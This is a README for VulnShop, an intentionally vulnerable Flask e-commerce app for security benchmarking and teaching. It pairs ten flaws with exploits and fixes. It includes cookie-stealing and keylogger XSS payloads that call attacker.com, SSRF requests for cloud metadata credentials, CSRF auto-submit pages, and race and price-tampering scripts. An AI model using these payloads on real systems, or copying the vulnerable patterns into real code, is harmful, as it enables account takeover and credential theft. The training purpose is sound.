# VulnShop — Deliberately Vulnerable Web Application

> **WARNING:** This application contains intentional security vulnerabilities.
> It is designed exclusively for security tool benchmarking, research, and education.
> **Never deploy in production or expose to untrusted networks.**

---

## Overview

VulnShop is a fake e-commerce platform built with Python/Flask and SQLite.
It ships with **10 intentional vulnerabilities** across 6 categories, each
clearly tagged in source code with `[VULN-N]` comments.

### Vulnerability Summary

| ID | Category | Severity | Endpoint | Source Location |
|----|----------|----------|----------|-----------------|
| VULN-1 | SQL Injection (Auth Bypass) | Critical | `POST /login` | `app.py:72` |
| VULN-2 | Reflected XSS | High | `GET /search` | `app.py:106`, `search.html:14` |
| VULN-3 | Stored XSS | High | `POST /products/<id>/review` | `app.py:127`, `product.html:22` |
| VULN-4 | SSRF #1 (URL Preview) | High | `GET /url_preview` | `app.py:238` |
| VULN-5 | SSRF #2 (Webhook) | High | `POST /webhook` | `app.py:266` |
| VULN-6 | Race Condition (Coupon) | Medium | `POST /apply_coupon` | `app.py:178` |
| VULN-7 | CSRF #1 (Profile) | Medium | `POST /profile` | `app.py:214`, `profile.html:17` |
| VULN-8 | CSRF #2 (Transfer) | High | `POST /transfer` | `app.py:145`, `transfer.html:26` |
| VULN-9 | Business Logic #1 (Negative Qty) | Medium | `POST /cart/add` | `app.py:335` |
| VULN-10 | Business Logic #2 (Price Tamper) | High | `POST /checkout` | `app.py:362` |

---

## Setup & Run

### Docker (recommended — no local dependencies)

```bash
# Build and start (single command)
docker compose up --build

# Access at http://localhost:5000
# Stop with Ctrl+C, or in background:
docker compose up -d --build
docker compose down
```

The SQLite database is stored in a named Docker volume (`db_data`) and
persists across restarts. To reset to a clean state:

```bash
docker compose down -v   # removes the volume
docker compose up -d
```

### Local Python (alternative)

```bash
python3 -m venv venv
source venv/bin/activate   # Windows: venv\Scripts\activate
pip install -r requirements.txt
python app.py
# Listening on http://0.0.0.0:5000
```

### Demo Accounts

| Username | Password | Balance | Role |
|----------|----------|---------|------|
| admin | admin123 | $9,999.99 | Administrator |
| alice | alice123 | $500.00 | User |
| bob | bob123 | $250.00 | User |

---

## Vulnerabilities — Detail

---

### VULN-1 · SQL Injection — Authentication Bypass

**Type:** SQL Injection
**Severity:** Critical
**Endpoint:** `POST /login`
**File:** `app.py` — `login()` function

#### Description

The login query is built by concatenating user-supplied input directly into an
SQL string. An attacker can inject SQL syntax to bypass the `username/password`
check entirely and authenticate as any user, including admin.

```python
# Vulnerable code (app.py)
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
user  = db.execute(query).fetchone()
```

#### How to Exploit

**Basic bypass (login as first user in DB):**
```
username: ' OR '1'='1' --
password: anything
```
Resulting query:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' --' AND password = 'anything'
```
The `--` comments out the password check. `'1'='1'` is always true, so the
first row (admin) is returned.

**Login as specific user:**
```
username: admin' --
password: anything
```

**curl:**
```bash
curl -s -c cookies.txt -X POST http://localhost:5000/login \
  -d "username=' OR '1'='1' --&password=x" -L
```

#### How to Fix

Use parameterized queries (prepared statements). Never concatenate user input into SQL.

```python
# Fixed code
user = db.execute(
    'SELECT * FROM users WHERE username = ? AND password = ?',
    (username, password)
).fetchone()
```

Additionally: hash passwords (bcrypt/argon2), implement account lockout after failed attempts.

---

### VULN-2 · Reflected XSS — Search Endpoint

**Type:** Cross-Site Scripting (Reflected)
**Severity:** High
**Endpoint:** `GET /search?q=<payload>`
**Files:** `app.py` — `search()`, `templates/search.html:14`

#### Description

The search query parameter `q` is wrapped with `Markup()` before being passed
to the Jinja2 template. `Markup()` tells Jinja2 the content is already safe,
bypassing auto-escaping. Any HTML/JavaScript in `q` is rendered verbatim in
the response.

```python
# Vulnerable code (app.py)
q = request.args.get('q', '')
return render_template('search.html', query=Markup(q), ...)
```

```html
<!-- search.html — renders raw HTML -->
<p>Results for: <strong>{{ query }}</strong></p>
```

#### How to Exploit

Open a browser and navigate to:
```
http://localhost:5000/search?q=<script>alert(document.cookie)</script>
```

Steal session cookies:
```
http://localhost:5000/search?q=<script>fetch('http://attacker.com/?c='+document.cookie)</script>
```

DOM-based keylogger:
```
http://localhost:5000/search?q=<img src=x onerror="document.onkeypress=function(e){fetch('http://attacker.com/?k='+e.key)}">
```

#### How to Fix

Remove `Markup()` — Jinja2 auto-escaping will then handle the output safely.
Never mark user-supplied input as trusted.

```python
# Fixed code
q = request.args.get('q', '')
return render_template('search.html', query=q, ...)  # Jinja2 escapes automatically
```

---

### VULN-3 · Stored XSS — Product Reviews

**Type:** Cross-Site Scripting (Stored / Persistent)
**Severity:** High
**Endpoint:** `POST /products/<id>/review` → `GET /products/<id>`
**Files:** `app.py` — `add_review()`, `templates/product.html:22`

#### Description

Review content is stored in the database without sanitization. When the product
page is rendered, reviews are output with the `| safe` Jinja2 filter, which
suppresses auto-escaping. Any JavaScript in a stored review executes in every
visitor's browser.

```python
# Vulnerable — no sanitization before INSERT
db.execute('INSERT INTO reviews (..., content) VALUES (?, ?, ?, ?)',
           (..., content))
```

```html
<!-- product.html — renders stored HTML as-is -->
<div>{{ r.content | safe }}</div>
```

#### How to Exploit

1. Log in as any user and navigate to a product page.
2. Submit a review with the payload:
   ```html
   <script>
     fetch('http://attacker.com/steal?c=' + encodeURIComponent(document.cookie));
   </script>
   ```
3. The script executes for every user who views that product page.

**Defacement payload:**
```html
<h1 style="color:red;position:fixed;top:0;left:0;width:100%;z-index:9999">HACKED</h1>
```

#### How to Fix

1. Remove `| safe` from the template — let Jinja2 escape the content.
2. (Optional) Apply server-side HTML sanitization using a library like `bleach`
   if rich text is required:

```python
import bleach
ALLOWED_TAGS = ['b', 'i', 'em', 'strong', 'p']
content = bleach.clean(content, tags=ALLOWED_TAGS, strip=True)
```

```html
<!-- Fixed template — no | safe filter -->
<div>{{ r.content }}</div>
```

---

### VULN-4 · SSRF #1 — URL Preview

**Type:** Server-Side Request Forgery
**Severity:** High
**Endpoint:** `GET /url_preview?url=<target>`
**File:** `app.py` — `url_preview()`

#### Description

The `url` parameter is passed directly to `requests.get()` with no validation
of scheme, hostname, or IP range. The server fetches any URL and returns the
response body to the user, allowing the attacker to probe internal services and
cloud metadata endpoints from the server's network perspective.

```python
# Vulnerable code
resp    = requests.get(url, timeout=5, allow_redirects=True)
content = resp.text[:3000]
```

#### How to Exploit

**AWS EC2 metadata (credentials exfiltration):**
```
GET /url_preview?url=http://169.254.169.254/latest/meta-data/
GET /url_preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**GCP metadata:**
```
GET /url_preview?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

**Internal service probe:**
```
GET /url_preview?url=http://localhost:5000/admin
GET /url_preview?url=http://192.168.1.1/admin
```

**Port scanning:**
```bash
for port in 22 80 443 3306 5432 6379 8080; do
  echo -n "Port $port: "
  curl -s "http://localhost:5000/url_preview?url=http://127.0.0.1:$port" | head -1
done
```

#### How to Fix

Implement a strict allowlist or blocklist:

```python
from urllib.parse import urlparse
import ipaddress

BLOCKED_HOSTS = {'169.254.169.254', 'metadata.google.internal', 'localhost', '0.0.0.0'}
ALLOWED_SCHEMES = {'https'}

def is_safe_url(url):
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ALLOWED_SCHEMES:
            return False
        hostname = parsed.hostname
        if hostname in BLOCKED_HOSTS:
            return False
        # Block private IP ranges
        addr = ipaddress.ip_address(hostname)
        if addr.is_private or addr.is_loopback or addr.is_link_local:
            return False
    except Exception:
        return False
    return True
```

---

### VULN-5 · SSRF #2 — Webhook

**Type:** Server-Side Request Forgery
**Severity:** High
**Endpoint:** `POST /webhook`
**File:** `app.py` — `webhook()`

#### Description

The `webhook_url` form field is passed to `requests.post()` without any URL
validation. The payload includes the current username, server timestamp, and
event type. An attacker can route the request to internal services or exfiltrate
the server's network identity.

```python
# Vulnerable code
resp = requests.post(webhook_url, json=payload, timeout=5)
```

#### How to Exploit

**Start a listener** (netcat or requestbin) and send:
```bash
curl -s -b cookies.txt -X POST http://localhost:5000/webhook \
  -d "webhook_url=http://attacker.com:9000/collect&event_type=payment_received"
```

The attacker's server receives the POST with the server's outbound IP and session data.

**Probe internal Kubernetes API:**
```
webhook_url=http://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

**Probe Redis (send arbitrary command via POST body):**
```
webhook_url=http://127.0.0.1:6379/
```

#### How to Fix

Apply the same URL validation as VULN-4. Additionally:
- Validate the URL resolves to an external, non-private IP before making the request.
- Use an allowlist of known external webhook providers if the use case is limited.
- Disable `allow_redirects` to prevent redirect-based bypasses.

---

### VULN-6 · Race Condition — Coupon Redemption (TOCTOU)

**Type:** Race Condition / Time-of-Check Time-of-Use
**Severity:** Medium
**Endpoint:** `POST /apply_coupon`
**File:** `app.py` — `apply_coupon()`

#### Description

The coupon redemption logic performs two separate, non-atomic operations:

1. **Check** — `SELECT` to verify `used_by IS NULL`
2. **Update** — `UPDATE` to set `used_by` and credit balance

A deliberate `time.sleep(0.3)` between these steps creates a large race window.
Multiple concurrent requests pass the check before any of them commits the update,
allowing a single-use coupon to be redeemed multiple times.

```python
# Vulnerable code — check and update are not atomic
coupon = db.execute('SELECT * FROM coupons WHERE code = ?', (code,)).fetchone()
if coupon['used_by'] is not None:       # CHECK
    return jsonify({'error': 'already used'}), 400
time.sleep(0.3)                          # Race window
db.execute('UPDATE coupons SET used_by = ? ...') # UPDATE
db.execute('UPDATE users SET balance = balance + ? ...')
```

#### How to Exploit

With session cookies saved to `cookies.txt`:

```bash
# Apply the same coupon 10 times simultaneously
for i in $(seq 10); do
  curl -s -b cookies.txt -X POST http://localhost:5000/apply_coupon \
    -d "code=FREECASH100" &
done
wait
```

Multiple requests pass the `used_by IS NULL` check before any commits,
crediting `$100` multiple times.

**Python concurrent exploit:**
```python
import requests, concurrent.futures, threading

session = requests.Session()
session.post('http://localhost:5000/login', data={'username':'alice','password':'alice123'})

def redeem():
    r = session.post('http://localhost:5000/apply_coupon', data={'code': 'FREECASH100'})
    print(r.json())

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
    futures = [ex.submit(redeem) for _ in range(10)]
```

#### How to Fix

Use an atomic conditional update with `WHERE used_by IS NULL`:

```python
# Fixed code — atomic check-and-update in a single statement
cursor = db.execute(
    'UPDATE coupons SET used_by = ? WHERE code = ? AND used_by IS NULL',
    (session['user_id'], code)
)
db.commit()

if cursor.rowcount == 0:
    return jsonify({'error': 'Coupon already used or not found'}), 400
```

If using a database with explicit transactions, `BEGIN EXCLUSIVE` also works:
```python
db.execute('BEGIN EXCLUSIVE')
# ... check and update inside the exclusive transaction
db.commit()
```

---

### VULN-7 · CSRF #1 — Profile Update

**Type:** Cross-Site Request Forgery
**Severity:** Medium
**Endpoint:** `POST /profile`
**Files:** `app.py` — `profile()`, `templates/profile.html:17`

#### Description

The profile update endpoint accepts `email` and `password` changes from any
`POST` request. There is no CSRF token, no `Origin`/`Referer` validation, and
no re-authentication required. An attacker can silently change a victim's
credentials by tricking them into visiting a malicious page.

#### How to Exploit

Host the following HTML on any domain (`http://attacker.com/csrf.html`):

```html
<!DOCTYPE html>
<html>
<body onload="document.getElementById('f').submit()">
  <form id="f" method="POST" action="http://localhost:5000/profile">
    <input type="hidden" name="email"    value="attacker@evil.com">
    <input type="hidden" name="password" value="hacked123">
  </form>
</body>
</html>
```

When a logged-in victim visits this page, their profile is immediately updated.
The attacker then logs in with the victim's username and the new password.

#### How to Fix

Implement the Synchronizer Token Pattern:

```python
import secrets
from flask import session

@app.before_request
def set_csrf_token():
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_hex(32)

def csrf_protect():
    if request.method == 'POST':
        token = request.form.get('csrf_token') or request.headers.get('X-CSRF-Token')
        if not token or token != session.get('csrf_token'):
            abort(403)
```

Add to every form:
```html
<input type="hidden" name="csrf_token" value="{{ session.csrf_token }}">
```

Alternatively, use `flask-wtf` which provides CSRF protection out of the box:
```python
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
```

---

### VULN-8 · CSRF #2 — Fund Transfer

**Type:** Cross-Site Request Forgery
**Severity:** High
**Endpoint:** `POST /transfer`
**Files:** `app.py` — `transfer()`, `templates/transfer.html:26`

#### Description

The fund transfer endpoint has no CSRF token. An attacker can force a logged-in
victim to transfer their entire balance to the attacker's account.

#### How to Exploit

```html
<!DOCTYPE html>
<html>
<body onload="document.getElementById('f').submit()">
  <form id="f" method="POST" action="http://localhost:5000/transfer">
    <input type="hidden" name="to_user" value="attacker_username">
    <input type="hidden" name="amount"  value="9999">
  </form>
</body>
</html>
```

**Automated lure (via XSS chain — combine with VULN-2 or VULN-3):**

If XSS is already achieved, trigger the transfer from JavaScript:
```javascript
fetch('/transfer', {
  method: 'POST',
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: 'to_user=attacker&amount=9999',
  credentials: 'include'
});
```

#### How to Fix

Same approach as VULN-7: add a CSRF token to the form and validate it on the
server before processing the transfer.

```python
if request.form.get('csrf_token') != session.get('csrf_token'):
    abort(403, 'Invalid CSRF token')
```

---

### VULN-9 · Business Logic #1 — Negative Quantity Cart

**Type:** Business Logic Flaw
**Severity:** Medium
**Endpoint:** `POST /cart/add` → `POST /checkout`
**File:** `app.py` — `add_to_cart()` (line ~335), `checkout()` (line ~362)

#### Description

The `quantity` field in the add-to-cart form is an integer read from POST data
with no minimum value check. A negative quantity creates a negative subtotal.
When the checkout is completed, the negative total is **subtracted** from the
user's balance — effectively crediting money to the user for "buying" products
at negative quantities.

```python
# Vulnerable code — no validation
quantity = int(request.form.get('quantity', 1))
```

#### How to Exploit

```bash
# Add Laptop Pro (price $999.99) with quantity -99
# Cart total: -99 * $999.99 = -$98,999.01
curl -s -b cookies.txt -X POST http://localhost:5000/cart/add \
  -d "product_id=1&quantity=-99"

# Checkout — negative total is DEDUCTED from balance, i.e. balance increases
curl -s -b cookies.txt -X POST http://localhost:5000/checkout \
  -d "total=-98999.01"
```

Or use the "Negative Quantity Test" card on the Cart page.

#### How to Fix

Validate quantity server-side before accepting it:

```python
quantity = int(request.form.get('quantity', 1))
if quantity < 1 or quantity > 100:   # reasonable bounds
    abort(400, 'Quantity must be between 1 and 100')
```

---

### VULN-10 · Business Logic #2 — Client-Side Price Tampering

**Type:** Business Logic Flaw
**Severity:** High
**Endpoint:** `POST /checkout`
**File:** `app.py` — `checkout()`, `templates/checkout.html:38`

#### Description

The order total is read from a hidden HTML form field (`<input name="total">`)
that is calculated by the frontend. The server trusts this value and charges it
directly. An attacker intercepts the form submission and changes `total` to an
arbitrarily small number (e.g. `0.01`), purchasing items for almost nothing.

```python
# Vulnerable code — total from form, not from DB
total = float(request.form.get('total', 0))
db.execute('UPDATE users SET balance = balance - ? WHERE id = ?', (total, user_id))
```

#### How to Exploit

1. Add any items to the cart and navigate to `/checkout`.
2. Intercept the `POST /checkout` request (Burp Suite / browser DevTools).
3. Modify the `total` field to `0.01`.
4. Forward the request — items are "purchased" for $0.01.

**curl:**
```bash
# First add a $999.99 item to the cart
curl -s -b cookies.txt -X POST http://localhost:5000/cart/add -d "product_id=1&quantity=1"

# Checkout with tampered total
curl -s -b cookies.txt -X POST http://localhost:5000/checkout -d "total=0.01"
```

Or use the "Quick Price Tamper Test" form on the checkout page.

#### How to Fix

**Never trust client-supplied prices.** Always recalculate the total server-side
from current database prices:

```python
@app.route('/checkout', methods=['POST'])
def checkout():
    db = get_db()
    # Recalculate total from DB — ignore client-supplied total
    items = db.execute('''
        SELECT SUM(c.quantity * p.price) AS total
        FROM cart c JOIN products p ON c.product_id = p.id
        WHERE c.user_id = ?
    ''', (session['user_id'],)).fetchone()

    total = items['total'] or 0
    # ... proceed with server-calculated total
```

---

## Architecture

```
vulnapp/
├── app.py               # Flask application — all routes and vulnerabilities
├── requirements.txt     # Python dependencies
├── vulnshop.db          # SQLite database (created on first run)
└── templates/
    ├── base.html        # Layout with navigation
    ├── login.html       # Login page (VULN-1)
    ├── register.html    # Registration page
    ├── index.html       # Dashboard
    ├── products.html    # Product catalog
    ├── product.html     # Product detail + reviews (VULN-3)
    ├── search.html      # Search results (VULN-2)
    ├── cart.html        # Shopping cart (VULN-9)
    ├── checkout.html    # Checkout (VULN-10)
    ├── transfer.html    # Fund transfer (VULN-6, VULN-8)
    ├── profile.html     # User profile (VULN-7)
    ├── url_preview.html # URL fetch (VULN-4)
    ├── webhook.html     # Webhook sender (VULN-5)
    └── admin.html       # Admin panel
```

## Technology Stack

| Component | Technology |
|-----------|-----------|
| Language | Python 3.10+ |
| Framework | Flask 3.x |
| Database | SQLite (via `sqlite3` stdlib) |
| HTTP Client | `requests` library |
| Templating | Jinja2 (auto-escape enabled, bypassed intentionally) |

## Benchmarking Notes

| Vulnerability | Detectable by SAST? | Detectable by DAST? | Detectable by manual review? |
|---------------|---------------------|---------------------|------------------------------|
| VULN-1 SQLi | Yes | Yes | Yes |
| VULN-2 Reflected XSS | Yes | Yes | Yes |
| VULN-3 Stored XSS | Yes | Yes | Yes |
| VULN-4 SSRF | Yes | Yes | Yes |
| VULN-5 SSRF | Yes | Yes | Yes |
| VULN-6 Race Condition | Partial | Partial (timing-based) | Yes |
| VULN-7 CSRF | Yes | Yes | Yes |
| VULN-8 CSRF | Yes | Yes | Yes |
| VULN-9 Biz Logic | No | Partial | Yes |
| VULN-10 Biz Logic | No | Partial | Yes |

## License

This project is provided for educational and security research purposes only.
The authors accept no liability for misuse.
